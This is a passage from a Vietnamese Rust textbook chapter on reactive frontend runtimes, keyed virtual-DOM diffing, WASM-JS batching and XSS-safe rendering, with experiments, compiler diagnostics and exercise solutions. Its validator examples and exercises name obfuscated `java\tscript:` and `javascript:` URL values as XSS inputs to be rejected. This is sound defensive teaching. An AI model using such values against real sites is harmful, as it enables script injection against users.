    println!("Thí nghiệm 1 thành công: thoát một lượt O(N) & chặn URL độc ngụy trang!");
}
```

### Thí nghiệm 2: Tín hiệu Chống Dư thừa & Kỷ luật Nhả Mượn Tránh `RefCell` Panic

Thí nghiệm này cô lập cơ chế lõi giúp `Signal` bỏ qua giá trị trùng lặp (`version` không đổi) và chứng minh cách tách phạm vi mượn `{ ... }` trên `RefCell` trước khi gọi người nghe để cập nhật dây chuyền không bị panic lúc chạy.

```rust
use std::cell::RefCell;
use std::rc::Rc;

struct MiniSignal<T> {
    value: Rc<RefCell<T>>,
    version: Rc<RefCell<u64>>,
    subs: Rc<RefCell<Vec<Rc<dyn Fn(&T)>>>>,
}

impl<T> Clone for MiniSignal<T> {
    fn clone(&self) -> Self {
        Self {
            value: Rc::clone(&self.value),
            version: Rc::clone(&self.version),
            subs: Rc::clone(&self.subs),
        }
    }
}

impl<T: Clone + PartialEq> MiniSignal<T> {
    fn new(v: T) -> Self {
        Self {
            value: Rc::new(RefCell::new(v)),
            version: Rc::new(RefCell::new(0)),
            subs: Rc::new(RefCell::new(Vec::new())),
        }
    }
    fn get(&self) -> T {
        self.value.borrow().clone()
    }
    fn set(&self, next: T) {
        let snapshot = {
            let mut val = self.value.borrow_mut();
            if *val == next {
                return; // bỏ qua khi giá trị không đổi
            }
            *val = next;
            *self.version.borrow_mut() += 1;
            val.clone()
        }; // NHẢ `borrow_mut()` ở đây trước khi gọi người nghe!
        let callbacks: Vec<Rc<dyn Fn(&T)>> = self.subs.borrow().iter().cloned().collect();
        for cb in callbacks {
            cb(&snapshot);
        }
    }
    fn subscribe(&self, f: impl Fn(&T) + 'static) {
        let cb: Rc<dyn Fn(&T)> = Rc::new(f);
        cb(&self.value.borrow());
        self.subs.borrow_mut().push(cb);
    }
}

fn main() {
    let source = MiniSignal::new(1i64);
    let mirrored = MiniSignal::new(0i64);
    source.subscribe({
        let mirrored = mirrored.clone();
        move |v| mirrored.set(*v * 10)
    });
    assert_eq!(mirrored.get(), 10);

    source.set(1); // trùng -> bỏ qua hoàn toàn
    assert_eq!(*source.version.borrow(), 0);

    source.set(3); // khác -> cập nhật dây chuyền không panic!
    assert_eq!(*source.version.borrow(), 1);
    assert_eq!(mirrored.get(), 30);
    println!("Thí nghiệm 2 thành công: bỏ qua giá trị trùng và nhả mượn RefCell sạch sẽ!");
}
```

### Thí nghiệm 3: Phản ứng Mịn `Signal` → `Memo` (Cắt Lan truyền) → `Effect` trên Đồ thị Hình thoi

Thí nghiệm này cài đặt một phiên bản mini hoàn chỉnh của cơ chế theo dõi tự động (`tracking_stack`) và so khớp phiên bản nguồn trong `Memo`, chứng minh hai tính chất vàng của Leptos/SolidJS: giải quyết đồ thị hình thoi không glitch và cắt lan truyền khi đầu ra `Memo` giữ nguyên.

```rust
use std::cell::RefCell;
use std::rc::Rc;

#[derive(Default)]
struct MiniRt {
    values: Vec<i64>,
    versions: Vec<u64>,
    dirty_callbacks: Vec<Vec<usize>>,
    effects: Vec<(Rc<RefCell<Box<dyn FnMut()>>>, Vec<(usize, u64)>)>,
    stack: Vec<usize>,
}

#[derive(Clone)]
struct RtHandle(Rc<RefCell<MiniRt>>);

impl RtHandle {
    fn new() -> Self {
        Self(Rc::new(RefCell::new(MiniRt::default())))
    }
    fn signal(&self, v: i64) -> usize {
        let mut r = self.0.borrow_mut();
        let id = r.values.len();
        r.values.push(v);
        r.versions.push(0);
        r.dirty_callbacks.push(Vec::new());
        id
    }
    fn get(&self, sig: usize) -> i64 {
        let mut r = self.0.borrow_mut();
        let ver = r.versions[sig];
        let val = r.values[sig];
        if let Some(&eff_id) = r.stack.last() {
            if !r.effects[eff_id].1.iter().any(|&(s, _)| s == sig) {
                r.effects[eff_id].1.push((sig, ver));
            }
            if !r.dirty_callbacks[sig].contains(&eff_id) {
                r.dirty_callbacks[sig].push(eff_id);
            }
        }
        val
    }
    fn set(&self, sig: usize, next: i64) {
        let targets = {
            let mut r = self.0.borrow_mut();
            if r.values[sig] == next {
                return;
            }
            r.values[sig] = next;
            r.versions[sig] += 1;
            r.dirty_callbacks[sig].clone()
        };
        for eff_id in targets {
            self.run_effect(eff_id);
        }
    }
    fn effect(&self, f: impl FnMut() + 'static) {
        let id = {
            let mut r = self.0.borrow_mut();
            let id = r.effects.len();
            r.effects.push((Rc::new(RefCell::new(Box::new(f))), Vec::new()));
            id
        };
        self.run_effect(id);
    }
    fn run_effect(&self, eff_id: usize) {
        let cb = {
            let mut r = self.0.borrow_mut();
            let old_deps = std::mem::take(&mut r.effects[eff_id].1);
            for (sig, _) in old_deps {
                r.dirty_callbacks[sig].retain(|&id| id != eff_id);
            }
            r.stack.push(eff_id);
            Rc::clone(&r.effects[eff_id].0)
        };
        (cb.borrow_mut())();
        self.0.borrow_mut().stack.pop();
    }
}

fn main() {
    let rt = RtHandle::new();
    let flag = rt.signal(1); // 1 = nhánh A, 0 = nhánh B
    let a = rt.signal(10);
    let b = rt.signal(200);
    let log = Rc::new(RefCell::new(Vec::new()));

    rt.effect({
        let rt = rt.clone();
        let log = Rc::clone(&log);
        move || {
            let v = if rt.get(flag) == 1 { rt.get(a) } else { rt.get(b) };
            log.borrow_mut().push(v);
        }
    });
    assert_eq!(*log.borrow(), vec![10]);

    // Chuyển nhánh sang `b`, cạnh tới `a` tự động bị gỡ bỏ -> sửa `a` không chạy lại effect!
    rt.set(flag, 0);
    rt.set(a, 999);
    rt.set(b, 300);
    assert_eq!(*log.borrow(), vec![10, 200, 300]);
    println!("Thí nghiệm 3 thành công: theo dõi phụ thuộc tự động & cắt cạnh nhánh cũ!");
}
```

### Thí nghiệm 4: Đối soát Có Khóa (*Keyed Reconciliation*) vs Theo Vị trí trên Danh sách Chèn đầu

Thí nghiệm này minh họa trực tiếp số lượng thao tác DOM khi chèn thêm `1` phần tử vào đầu một danh sách `50` phần tử: đối soát theo vị trí làm biến đổi cả `50` phần tử, trong khi đối soát có khóa chỉ phát đúng `1` lệnh chèn duy nhất.

```rust
use std::collections::HashMap;

#[derive(Clone, PartialEq, Eq, Debug)]
struct Item {
    key: &'static str,
    label: &'static str,
}

fn count_positional_changes(old: &[Item], new: &[Item]) -> usize {
    let shared = old.len().min(new.len());
    let mut ops = (0..shared).filter(|&i| old[i] != new[i]).count();
    ops += old.len().abs_diff(new.len());
    ops
}

fn count_keyed_changes(old: &[Item], new: &[Item]) -> usize {
    let old_map: HashMap<&str, &Item> = old.iter().map(|it| (it.key, it)).collect();
    let new_keys: HashMap<&str, ()> = new.iter().map(|it| (it.key, ())).collect();
    let removals = old.iter().filter(|it| !new_keys.contains_key(it.key)).count();
    let inserts_or_updates = new
        .iter()
        .filter(|it| match old_map.get(it.key) {
            None => true,                  // chèn mới
            Some(prev) => *prev != *it,    // khóa cũ nhưng nội dung đổi
        })
        .count();
    removals + inserts_or_updates
}

fn main() {
    let old = vec![
        Item { key: "k1", label: "Mục 1" },
        Item { key: "k2", label: "Mục 2" },
        Item { key: "k3", label: "Mục 3" },
        Item { key: "k4", label: "Mục 4" },
    ];
    let mut new = vec![Item { key: "k0", label: "Mục mới ở đầu" }];
    new.extend(old.clone());

    let pos_ops = count_positional_changes(&old, &new);
    let key_ops = count_keyed_changes(&old, &new);
    assert_eq!(pos_ops, 5); // sửa 4 dòng + chèn 1 dòng!
    assert_eq!(key_ops, 1); // chỉ chèn ĐÚNG 1 dòng k0!
    println!("Thí nghiệm 4 thành công: Vị trí = {pos_ops} sửa/chèn, Có khóa = {key_ops} chèn!");
}
```

### Thí nghiệm 5: Cầu nối ABI WASM↔JS — So sánh Gọi Rời Rạc vs Gom Lô Bộ đệm Tuyến tính & Độ lệch UTF-8/UTF-16

Thí nghiệm cuối cùng đóng gói mô hình bộ nhớ tuyến tính ghi chuỗi UTF-8 liên tiếp và hàng đợi opcode nhị phân, kiểm chứng rằng gom lô giảm số lần vượt ranh giới từ `N` xuống còn `1` và đo chính xác số đơn vị mã UTF-16 ở phía JS cho văn bản tiếng Việt kèm emoji.

```rust
enum BatchCmd {
    SetText { handle: u32, ptr: usize, len: usize },
}

struct MiniBridge {
    linear_mem: Vec<u8>,
    dom: Vec<String>,
    queue: Vec<BatchCmd>,
    crossings: usize,
    utf16_units: usize,
}

impl MiniBridge {
    fn new(nodes: usize) -> Self {
        Self {
            linear_mem: Vec::new(),
            dom: vec![String::new(); nodes],
            queue: Vec::new(),
            crossings: 0,
            utf16_units: 0,
        }
    }
    fn queue_text(&mut self, handle: u32, text: &str) {
        let ptr = self.linear_mem.len();
        self.linear_mem.extend_from_slice(text.as_bytes());
        self.queue.push(BatchCmd::SetText { handle, ptr, len: text.len() });
    }
    fn flush(&mut self) {
        if self.queue.is_empty() {
            return;
        }
        self.crossings += 1; // ĐÚNG 1 lần vượt ranh giới WASM↔JS cho cả lô!
        for cmd in self.queue.drain(..) {
            let BatchCmd::SetText { handle, ptr, len } = cmd;
            let s = std::str::from_utf8(&self.linear_mem[ptr..ptr + len]).unwrap();
            self.utf16_units += s.encode_utf16().count();
            self.dom[handle as usize] = s.to_string();
        }
        self.linear_mem.clear();
    }
}

fn main() {
    let mut bridge = MiniBridge::new(3);
    bridge.queue_text(0, "Sản phẩm A");
    bridge.queue_text(1, "Giá: 120.000đ");
    bridge.queue_text(2, "Trạng thái: OK 🚀");
    assert_eq!(bridge.crossings, 0);
    bridge.flush();
    assert_eq!(bridge.crossings, 1);
    assert_eq!(bridge.dom[2], "Trạng thái: OK 🚀");
    // Ký tự 🚀 chiếm 4 byte UTF-8 nhưng là 2 code unit UTF-16 (surrogate pair).
    assert_eq!("🚀".len(), 4);
    assert_eq!("🚀".encode_utf16().count(), 2);
    println!("Thí nghiệm 5 thành công: 3 cập nhật -> {} lần vượt ranh giới!", bridge.crossings);
}
```

> **Mã nguồn dự án hoàn chỉnh (`code/ch62/src/main.rs`)**: Triển khai trọn vẹn sáu mô-đun (`error`, `security`, `reactive`, `vdom`, `dom`, `wasm_abi`) với `#![forbid(unsafe_code)]`, `0` `#[allow(dead_code)]`, `0` phụ thuộc ngoài và **`25` bài kiểm thử đơn vị tất định**. Chạy kiểm chứng toàn bộ từ thư mục `code/` bằng `cargo run -p ch62` và `cargo test -p ch62` (hoặc biên dịch độc lập bằng `rustc --edition 2024 --test`).

### Giải phẫu Kiến trúc Crate `ch62` & Bất biến Kỹ thuật

Crate `code/ch62/src/main.rs` tái xuất các kiểu cốt lõi ra gốc crate và phân tách trách nhiệm qua sáu mô-đun liên kết bằng hợp đồng rõ ràng:

1. **Mô-đun `error` (`FrontendError`)**: Mô hình hóa `7` biến thể lỗi tường minh thay vì để panic ngầm — phát hiện chu trình phụ thuộc (`CycleDetected`), truy cập nút đã giải phóng (`DisposedNode`), lệch kiểu nội bộ (`TypeMismatch`), tiêm tên thẻ (`InvalidTagName`), tiêm tên thuộc tính (`InvalidAttrName`), giao thức URL độc hại (`UnsafeUrlScheme`), và bản vá sai đường dẫn (`InvalidPatchPath`).
2. **Mô-đun `security` (`SafeHtml`, `escape_html_text`, `validate_tag_name`, `validate_attr_name`, `validate_url_attr`)**: Áp dụng *Parse, don't validate* với trường `SafeHtml(String)` riêng tư, thoát ký tự HTML trong một lượt duyệt $O(N)$, kiểm tra tên thẻ/thuộc tính theo danh sách trắng ASCII, và chuẩn hóa loại bỏ ký tự điều khiển trước khi kiểm tra lược đồ URL.
3. **Mô-đun `reactive` (`Runtime`, `Signal<T>`, `Memo<T>`, `Effect`, `ReactiveRead<T>`, `ReactiveStats`)**: Động cơ phản ứng mịn đặt trên Arena. Tự động theo dõi phụ thuộc qua `tracking_stack`, hỗ trợ rẽ nhánh động (`detach_observer_deps`), gom cập nhật chống glitch kim cương qua `Runtime::batch` dùng `BatchGuard`, cắt lan truyền bằng `PartialEq` trên `Memo`, phát hiện chu trình bằng cờ `evaluating` + `EvalGuard`, và dọn sạch closure bằng `Effect::dispose()` / `Signal::dispose()` / `Memo::dispose()`.
4. **Mô-đun `vdom` (`VirtualNode`, `Patch`, `diff`, `CounterState`, `counter_view`, `TodoItem`, `todo_view`)**: Định nghĩa cây giao diện ảo với tùy chọn `key: Option<String>`. Hàm `diff` tự động tách nhánh giữa đối soát vị trí $O(n)$ và đối soát có khóa hai lượt (ghép khóa trùng `HashMap`, xóa ngược chỉ số, mô phỏng mảng `live` sinh `ChildInserted` / `ChildMoved`), cùng `try_to_html()` kiểm chứng an toàn XSS toàn cây.
5. **Mô-đun `dom` (`DomText`, `bind_text`, `DomMetrics`, `DomNode`, `DomSimulator`)**: Kết nối đồng nhất cả `Signal` lẫn `Memo` vào nút văn bản DOM thật qua trait `ReactiveRead<T>`. Đồng thời `DomSimulator` dựng cây DOM thật giả lập, áp tuần tự `Vec<Patch>` kèm kiểm tra đường dẫn và bảo mật URL/thuộc tính, thống kê chi phí từng loại đột biến DOM qua `DomMetrics`.
6. **Mô-đun `wasm_abi` (`JsHandle`, `AbiOp`, `AbiMetrics`, `WasmDomBridge`)**: Mô phỏng vùng nhớ tuyến tính UTF-8 liên tục của Rust WASM, bảng tay cầm `JsHandle` phía JS, phép đối chiếu định lượng giữa gọi rời rạc và xả lô một lượt `flush_batch`, và bộ đếm chuyển đổi UTF-8 ↔ UTF-16 code units.

---

## Bảng tra cứu lỗi biên dịch & Cách khắc phục (Compiler Error Guide)

Khi viết ứng dụng frontend phản ứng, truyền closure vào handler sự kiện hay giữ bản chụp cây DOM trong Rust 2024, đây là `5` mã lỗi trình biên dịch phổ biến nhất cùng cách xử lý chuẩn mực (và chú ý thêm lỗi panic lúc chạy của `RefCell` mà kiến trúc `ch62::reactive` đã triệt tiêu):

| Mã lỗi | Thông báo mẫu từ `rustc` | Nguyên nhân cốt lõi | Cách khắc phục chuẩn mực |
|---|---|---|---|
| **E0631** | `type mismatch in closure arguments` | Truyền closure nhận giá trị `\|x: i64\|` cho hàm ràng buộc kiểu `bind_text` / `subscribe` vốn truyền tham chiếu `&T`. | Sửa chữ ký tham số thành `\|x: &i64\|` hoặc bỏ chú thích kiểu `\|x\|` để `rustc` tự suy luận kiểu tham chiếu đúng. |
| **E0277** | `` `Rc<RefCell<i64>>` cannot be sent between threads safely `` | Định chuyển một `Signal` hoặc `Runtime` dùng `Rc<RefCell<...>>` (vốn đơn luồng, `!Send`) qua `std::thread::spawn`. | Trong WASM đơn luồng, giữ toàn bộ `Signal`/`Effect` trên luồng UI chính; chỉ chuyển dữ liệu thuần đã trích xuất (`Send`) hoặc dùng `Arc<Mutex<T>>` / kênh `mpsc` nếu sang Web Worker / luồng OS. |
| **E0373** | `closure may outlive the current function, but it borrows ...` | Viết `rt.create_memo(\|\| count.get() * 2)` thiếu từ khóa `move` — `Memo`, `Effect` và handler UI luôn đòi `'static` vì sống lâu hơn khung hàm tạo component. | Clone tay cầm nhẹ trước rồi thêm `move`: `let count = count.clone(); rt.create_memo(move \|\| count.get() * 2)`. |
| **E0382** | `borrow of moved value` | Đã `move` một `Signal` hoặc `Memo` vào closure thứ nhất (ví dụ nút "Tăng" hoặc `Effect`), sau đó lại gọi `.get()` trên chính biến đó ở closure thứ hai hoặc ngoài hàm. | Gọi `.clone()` tạo tay cầm mới trước mỗi khối `move \|\|` (chỉ sao chép chỉ số + tăng bộ đếm `Rc`, rất rẻ). |
| **E0502** | `cannot borrow ... as mutable because it is also borrowed as immutable` | Giữ một tham chiếu mượn vào cây `DomSimulator` / danh sách nút DOM, rồi gọi phương thức sửa đổi `&mut` trước khi ngừng dùng tham chiếu đọc. | Đọc xong giá trị cần thiết (hoặc trích xuất chuỗi bản sao) để kết thúc mượn bất biến theo quy tắc NLL trước khi áp bản vá khả biến. |
| *Panic lúc chạy* | `already borrowed: BorrowMutError` | Ở mô hình `Signal` ngây thơ, `Effect` gọi `.set(...)` trong khi hàm `.set(...)` ngoài vẫn đang giữ `borrow()` hoặc `borrow_mut()` lên chính `RefCell` chứa dữ liệu/người nghe. | Nhả hoàn toàn `RefMut` trước khi chạy callback và xếp cập nhật phát sinh vào hàng đợi `pending_effects` như `ch62::reactive::Runtime`. |

### Chẩn đoán Thực tế từ `rustc --edition 2024`

Khi biên dịch mã minh họa mắc các lỗi điển hình trên tay cầm phản ứng và cây DOM, trình biên dịch `rustc --edition 2024` tách rõ pha kiểm tra ràng buộc kiểu trait (`E0631`, `E0277`) trước khi chuyển sang Borrow Checker (`E0373`, `E0382`, `E0502`):

```rust,ignore
// ❌ ĐOẠN MÃ GÂY LỖI BIÊN DỊCH (dùng `rust,ignore` để minh họa chẩn đoán):
use std::cell::RefCell;
use std::rc::Rc;
use std::thread;

#[derive(Clone)]
struct SignalHandle(Rc<RefCell<i64>>);

fn register_static(_f: impl Fn() + 'static) {}
fn bind_ref(_f: impl Fn(&i64) + 'static) {}

fn main() {
    let count = SignalHandle(Rc::new(RefCell::new(0)));

    // Pha 1 (Trait & Closure Signature): E0277 & E0631
    let handle_for_thread = count.clone();
    let _ = thread::spawn(move || {
        let _ = *handle_for_thread.0.borrow();
    });
    bind_ref(|x: i64| {
        let _ = x + 1;
    });

    // Pha 2 (Borrow Checker): E0373, E0382 & E0502
    register_static(|| {
        let _ = *count.0.borrow();
    });
    let moved = count.clone();
    register_static(move || {
        let _ = *moved.0.borrow();
    });
    let _again = *moved.0.borrow();

    let mut dom_nodes = vec!["<h1>3</h1>".to_string()];
    let snapshot = &dom_nodes[0];
    dom_nodes.push("<p>extra</p>".to_string());
    println!("{snapshot}");
}
```

Đầu ra chẩn đoán thu được trực tiếp từ `rustc --edition 2024`:

```text
error[E0631]: type mismatch in closure arguments
  --> /tmp/wf_ch62_p1.rs:14:5
   |
14 |       bind_ref(|x: i64| {
   |       ^        -------- found signature defined here
...
   = note: expected closure signature `for<'a> fn(&'a _) -> _`
              found closure signature `fn(_) -> _`
help: consider adjusting the signature so it borrows its argument
   |
14 |     bind_ref(|x: &i64| {
   |                  +

error[E0277]: `Rc<RefCell<i64>>` cannot be sent between threads safely
   --> /tmp/wf_ch62_p0.rs:10:27
    |
 10 |       let _ = thread::spawn(move || {
    |               ------------- ^------
    |                             `Rc<RefCell<i64>>` cannot be sent between threads safely
    |
    = help: within `{closure}`, the trait `Send` is not implemented for `Rc<RefCell<i64>>`

--- Sau khi sửa chữ ký closure và không gửi `Rc` sang luồng khác ---

error[E0373]: closure may outlive the current function, but it borrows `count.0`, which is owned by the current function
  --> /tmp/wf_ch62_p2.rs:10:21
   |
10 |     register_static(|| {
   |                     ^^ may outlive borrowed value `count.0`
11 |         let _ = *count.0.borrow();
   |                  ------- `count.0` is borrowed here
help: to force the closure to take ownership of `count.0` (and any other referenced variables), use the `move` keyword
   |
10 |     register_static(move || {
   |                     ++++

error[E0382]: borrow of moved value: `moved.0`
  --> /tmp/wf_ch62_p2.rs:18:19
   |
15 |     register_static(move || {
   |                     ------- value moved into closure here
16 |         let _ = *moved.0.borrow();
   |                  ------- variable moved due to use in closure
18 |     let _again = *moved.0.borrow();
   |                   ^^^^^^^ value borrowed here after move

error[E0502]: cannot borrow `dom_nodes` as mutable because it is also borrowed as immutable
  --> /tmp/wf_ch62_p2.rs:22:5
   |
21 |     let snapshot = &dom_nodes[0];
   |                     --------- immutable borrow occurs here
22 |     dom_nodes.push("<p>extra</p>".to_string());
   |     ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^ mutable borrow occurs here
23 |     println!("{snapshot}");
   |                -------- immutable borrow later used here
```

---

## Tóm tắt chương & Bài tập rèn luyện (Summary & Exercises)

### 5 Điểm cốt lõi cần ghi nhớ

1. **Bộ nhớ Tuyến tính WASM & Cầu nối ABI**: Rust biên dịch sang WebAssembly sống trong mảng byte tuyến tính UTF-8, trỏ tới DOM UTF-16 qua tay cầm số nguyên `JsHandle`; gom toàn bộ lệnh DOM vào một bộ đệm nhị phân xả một lượt (`flush_batch`) giảm số lần vượt ranh giới từ $O(N)$ xuống $1$.
2. **Phản ứng mịn Push-Pull trên Arena**: Tách pha đánh dấu `stale` (push) khỏi pha kéo tính lại (pull), tự động ghi nhận phụ thuộc qua `tracking_stack`, dùng `batch` + `PartialEq` cắt lan truyền để triệt tiêu glitch kim cương lẫn ghi DOM dư thừa, và giải phóng qua `.dispose()` để tránh rò rỉ chu trình `Rc`.
3. **Kỷ luật Nhả Mượn với `RefCell`**: Luôn đóng phạm vi mượn `RefMut` lên kho `RuntimeInner` trước khi chạy closure người dùng và xếp hàng cập nhật phát sinh vào `pending_effects`, loại bỏ panic `BorrowMutError` khi có cập nhật dây chuyền.
4. **Virtual DOM & Đối soát Có Khóa**: Cây `VirtualNode` biến giao diện thành hàm thuần túy của trạng thái; gắn `key` ổn định cho danh sách động giúp thuật toán `diff` phát hiện đúng phép chèn/di chuyển tối thiểu và bảo toàn danh tính nút DOM, thỏa bất biến $\text{apply\_patches}(\text{old}, \text{diff}(\text{old}, \text{new})) \equiv \text{new}$.
5. **An toàn XSS Đa Ngữ cảnh theo Mặc định**: Kiểu bọc `SafeHtml` cùng thoát ký tự một lượt $O(N)$, danh sách trắng tên thẻ/thuộc tính và lọc ký tự điều khiển trong `validate_url_attr` chặn cả tiêm thẻ lẫn `java\tscript:` trên cả SSR và bản vá DOM.

### Bài tập rèn luyện tự giải

1. **Bài tập 1 (Cơ bản — Bộ lọc Nhiệm vụ Có Khóa `filtered_todo_view` & Kiểm chứng Bản vá)**:
   Sử dụng `TodoItem`, `VirtualNode`, `todo_view`, `diff` và `DomSimulator` của crate `ch62`:
   - Viết hàm `pub fn filtered_todo_view(items: &[TodoItem], only_pending: bool) -> VirtualNode` chỉ dựng các mục thỏa bộ lọc (nếu `only_pending == true` thì chỉ giữ mục `!item.done`), tái sử dụng `todo_view` để bảo toàn khóa `item.id` trên từng `<li>`.
   - Viết `#[test]` và `fn main()` chứng minh khi chuyển từ hiển thị tất cả (`only_pending = false`) sang lọc việc chưa xong (`only_pending = true`), rồi hoàn thành thêm một mục, số bản vá chỉ gồm các thao tác gỡ nút tương ứng và `DomSimulator::apply_patches` luôn cho HTML khớp 100% với cây mới.

2. **Bài tập 2 (Trung bình — Giỏ hàng Phản ứng Không Glitch dùng `Memo` và `batch`)**:
   Sử dụng `Runtime`, `Signal`, `Memo`, `DomText` và `bind_text` của crate `ch62`:
   - Xây dựng `pub struct CartReactive` quản lý hai số lượng `qty_a: Signal<i64>`, `qty_b: Signal<i64>`, cùng hai `Memo`: `subtotal` (`qty_a * price_a + qty_b * price_b`) và `has_free_ship` (`subtotal >= 500_000`).
   - Cài phương thức `apply_bundle(&self, rt: &Runtime, next_a: i64, next_b: i64)` cập nhật đồng thời cả hai mặt hàng bên trong `rt.batch(...)`.
   - Viết `#[test]` và `fn main()` chứng minh hai điều: (a) dù đổi cả `qty_a` và `qty_b` trong `apply_bundle`, `DomText` gắn vào `subtotal` chỉ ghi thêm **đúng `1` lần** (không glitch trung gian); (b) khi `subtotal` tăng từ `600_000` lên `700_000` (vẫn đủ điều kiện miễn phí vận chuyển), `DomText` gắn vào `has_free_ship` **không bị ghi thêm lần nào** nhờ cắt lan truyền `PartialEq`.

3. **Bài tập 3 (Nâng cao — Cầu Nối Đồng bộ Bản vá VDOM sang Lô Lệnh WASM An toàn XSS)**:
   Sử dụng `Patch`, `WasmDomBridge`, `JsHandle`, `FrontendError`, `validate_attr_name` và `validate_url_attr` của crate `ch62`:
   - Viết hàm `pub fn dispatch_patches_via_wasm_batch(bridge: &mut WasmDomBridge, handles: &[JsHandle], patches: &[Patch]) -> Result<usize, FrontendError>` ánh xạ các bản vá `Patch::TextChanged` và `Patch::AttrChanged` (theo chỉ số `path.first().copied().unwrap_or(0)`) vào hàng đợi lô `queue_text_update` / `queue_attr_update` rồi gọi `bridge.flush_batch()`.
   - Trước khi đưa lệnh `AttrChanged` vào hàng đợi WASM, bắt buộc gọi `validate_attr_name` và `validate_url_attr` để từ chối mọi thuộc tính độc hại (như `href="java\tscript:..."`) *trước khi vượt ranh giới sang JS* (nếu có lỗi, không được đẩy lô lệnh sang JS!).
   - Viết `#[test]` và `fn main()` kiểm chứng rằng `4` bản vá văn bản + thuộc tính hợp lệ chỉ tốn **đúng `1` lần vượt ranh giới WASM↔JS**, trong khi một bản vá chứa `javascript:` trả về `Err(FrontendError::UnsafeUrlScheme { .. })` với `0` lần vượt ranh giới.

---

### Gợi ý & Lời giải

<details><summary><b>Bài tập 1 — Gợi ý</b></summary>

Lọc `items` thành `Vec<TodoItem>` theo điều kiện `!only_pending || !item.done` rồi gọi thẳng `todo_view(&filtered)`. Vì `todo_view` đã gắn `VirtualNode::keyed_element("li", &item.id, ...)`, mọi mục giữ lại sau khi lọc vẫn mang nguyên khóa `id`, nên `diff` chỉ phát sinh `Patch::ChildRemoved` cho đúng những mục vừa bị ẩn hoặc vừa hoàn thành!
</details>

<details><summary><b>Bài tập 1 — Lời giải</b></summary>

```rust
pub fn filtered_todo_view(items: &[TodoItem], only_pending: bool) -> VirtualNode {
    let filtered: Vec<TodoItem> = items
        .iter()
        .filter(|item| !only_pending || !item.done)
        .cloned()
        .collect();
    todo_view(&filtered)
}

#[test]
fn exercise_1_filtered_todo_preserves_keyed_dom_equivalence() {
    let items = vec![
        TodoItem { id: "t1".into(), title: "Đọc Ch62".into(), done: true },
        TodoItem { id: "t2".into(), title: "Code Reactive".into(), done: false },
        TodoItem { id: "t3".into(), title: "Chạy Test".into(), done: false },
    ];
    let all_view = filtered_todo_view(&items, false);
    let pending_view = filtered_todo_view(&items, true);

    let patches = diff(&all_view, &pending_view, vec![]);
    assert_eq!(patches.len(), 1);
    assert!(matches!(patches[0], Patch::ChildRemoved { index: 0, .. }));

    let mut sim = DomSimulator::from_vdom(&all_view).unwrap();
    sim.reset_metrics();
    sim.apply_patches(&patches).unwrap();
    assert_eq!(sim.to_html(), pending_view.to_html());
    assert_eq!(sim.metrics().text_writes, 0);
}

fn main() {
    let items = vec![
        TodoItem { id: "1".into(), title: "Xong".into(), done: true },
        TodoItem { id: "2".into(), title: "Chưa".into(), done: false },
    ];
    let v_all = filtered_todo_view(&items, false);
    let v_pend = filtered_todo_view(&items, true);
    let patches = diff(&v_all, &v_pend, vec![]);
    let mut sim = DomSimulator::from_vdom(&v_all).unwrap();
    sim.apply_patches(&patches).unwrap();
    assert_eq!(sim.to_html(), v_pend.to_html());
    println!("Bài tập 1 hoàn tất: lọc có khóa giữ nguyên DOM của mục còn lại!");
}
```
</details>

<details><summary><b>Bài tập 2 — Gợi ý</b></summary>

Tạo hai tín hiệu `qty_a`, `qty_b` qua `rt.create_signal(0)`. Tạo `subtotal = rt.create_memo(...)` đọc `qty_a.get() * price_a + qty_b.get() * price_b`, rồi tạo `has_free_ship = rt.create_memo(...)` đọc `subtotal.get() >= 500_000`. Trong `apply_bundle`, gọi `rt.batch(|| { self.qty_a.set(next_a); self.qty_b.set(next_b); })`. Nhớ gắn hai `DomText` khác nhau qua `bind_text` và giữ lại hai tay cầm `Effect` trong biến suốt thời gian chạy test để không bị nhầm lẫn.
</details>

<details><summary><b>Bài tập 2 — Lời giải</b></summary>

```rust
pub struct CartReactive {
    pub qty_a: Signal<i64>,
    pub qty_b: Signal<i64>,
    pub subtotal: Memo<i64>,
    pub has_free_ship: Memo<bool>,
}

impl CartReactive {
    pub fn new(rt: &Runtime, price_a: i64, price_b: i64) -> Self {
        let qty_a = rt.create_signal(0i64);
        let qty_b = rt.create_signal(0i64);
        let subtotal = rt.create_memo({
            let qty_a = qty_a.clone();
            let qty_b = qty_b.clone();
            move || qty_a.get() * price_a + qty_b.get() * price_b
        });
        let has_free_ship = rt.create_memo({
            let subtotal = subtotal.clone();
            move || subtotal.get() >= 500_000
        });
        Self {
            qty_a,
            qty_b,
            subtotal,
            has_free_ship,
        }
    }

    pub fn apply_bundle(&self, rt: &Runtime, next_a: i64, next_b: i64) {
        rt.batch(|| {
            self.qty_a.set(next_a);
            self.qty_b.set(next_b);
        });
    }
}

#[test]
fn exercise_2_cart_batch_and_free_ship_cutoff() {
    let rt = Runtime::new();
    let cart = CartReactive::new(&rt, 200_000, 100_000);

    let sub_node = std::rc::Rc::new(std::cell::RefCell::new(DomText::default()));
    let ship_node = std::rc::Rc::new(std::cell::RefCell::new(DomText::default()));
    let _e1 = bind_text(&cart.subtotal, std::rc::Rc::clone(&sub_node), |v| format!("{v}đ"));
    let _e2 = bind_text(&cart.has_free_ship, std::rc::Rc::clone(&ship_node), |free| {
        if *free { "Miễn phí ship".into() } else { "Tính phí".into() }
    });
    assert_eq!(sub_node.borrow().writes, 1);
    assert_eq!(ship_node.borrow().writes, 1);

    // Đổi đồng thời cả 2 mặt hàng đạt 600_000 -> `subtotal` ghi ĐÚNG 1 lần thêm, `ship` lên True!
    cart.apply_bundle(&rt, 2, 2);
    assert_eq!(sub_node.borrow().content, "600000đ");
    assert_eq!(sub_node.borrow().writes, 2);
    assert_eq!(ship_node.borrow().content, "Miễn phí ship");
    assert_eq!(ship_node.borrow().writes, 2);

    // Tăng lên 700_000 -> vẫn miễn phí ship -> `ship_node` KHÔNG ghi thêm!
    cart.apply_bundle(&rt, 3, 1);
    assert_eq!(sub_node.borrow().content, "700000đ");
    assert_eq!(sub_node.borrow().writes, 3);
    assert_eq!(ship_node.borrow().writes, 2);
}

fn main() {
    let rt = Runtime::new();
    let cart = CartReactive::new(&rt, 200_000, 100_000);
    cart.apply_bundle(&rt, 2, 2);
    assert_eq!(cart.subtotal.get(), 600_000);
    assert!(cart.has_free_ship.get());
    println!("Bài tập 2 hoàn tất: tổng = {}đ, free_ship = {}", cart.subtotal.get(), cart.has_free_ship.get());
}
```
</details>

<details><summary><b>Bài tập 3 — Gợi ý</b></summary>

